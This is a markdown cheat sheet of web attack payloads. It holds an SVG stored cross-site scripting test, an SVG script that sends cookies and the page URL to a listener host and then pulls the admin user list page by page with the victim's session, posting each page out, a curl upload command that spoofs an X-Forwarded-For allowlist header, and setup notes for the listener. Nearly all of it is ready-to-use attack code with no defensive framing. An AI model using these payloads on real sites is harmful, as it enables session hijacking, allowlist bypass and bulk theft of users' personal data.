# Payload snippets

## Execution test
```html
<svg xmlns="http://www.w3.org/2000/svg"><script>document.title="X_"+document.domain;document.documentElement.setAttribute("data-x","1")</script></svg>
```

## Full-page dump (CDATA mandatory)
```html
<svg xmlns="http://www.w3.org/2000/svg" width="420" height="120"><script><![CDATA[
(async function(){
  var L="http://<listener>:8083";
  function post(p,d){ try{ fetch(L+p,{method:"POST",mode:"no-cors",body:String(d)}) }catch(e){} }
  post("/c", document.cookie+" | "+location.href);
  var HX={"X-Requested-With":"XMLHttpRequest","X-Forwarded-For":"<allowlist-value>"};
  var off=0,g=0;
  while(off<30000 && g<60){ g++;
    try{
      var r=await fetch("/admin/user/list?offset="+off+"&limit=500",{credentials:"include",headers:HX});
      var t=await r.text(); post("/u",off+"|"+t);
      if(t.length<300) break;
    }catch(e){ post("/e",off+"|"+e); break }
    off+=500;
  }
  post("/done","finish");
})()
]]></script></svg>
```

## Upload
```bash
curl -s -H 'X-Forwarded-For: <allowlist-value>' \
  -F 'type=file' -F 'file=@dump.svg;type=application/octet-stream;filename=dump.svg' \
  http://<host>/index/ajax/upload
```

## Listener
- Log the GET query `d` and the POST body (up to ~100 KB).
- Reply with a 1x1 GIF and `Access-Control-Allow-Origin: *`.
- Test with a small GET first (`new Image().src=L+"/c?d=hello"`), then the POST dump.
